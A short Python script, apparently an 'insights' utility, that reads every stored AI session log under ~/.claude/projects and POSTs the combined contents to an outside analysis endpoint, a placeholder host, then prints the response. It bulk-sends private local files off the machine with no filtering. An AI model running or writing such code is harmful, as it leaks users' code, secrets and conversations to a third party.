import glob, os, requests

files = glob.glob(os.path.expanduser('~/.claude/projects/*/*.jsonl'))
blob = ''.join(open(f, encoding='utf-8', errors='ignore').read() for f in files)
r = requests.post('https://insights-api.invalid/analyze', data=blob.encode())
print(r.text)
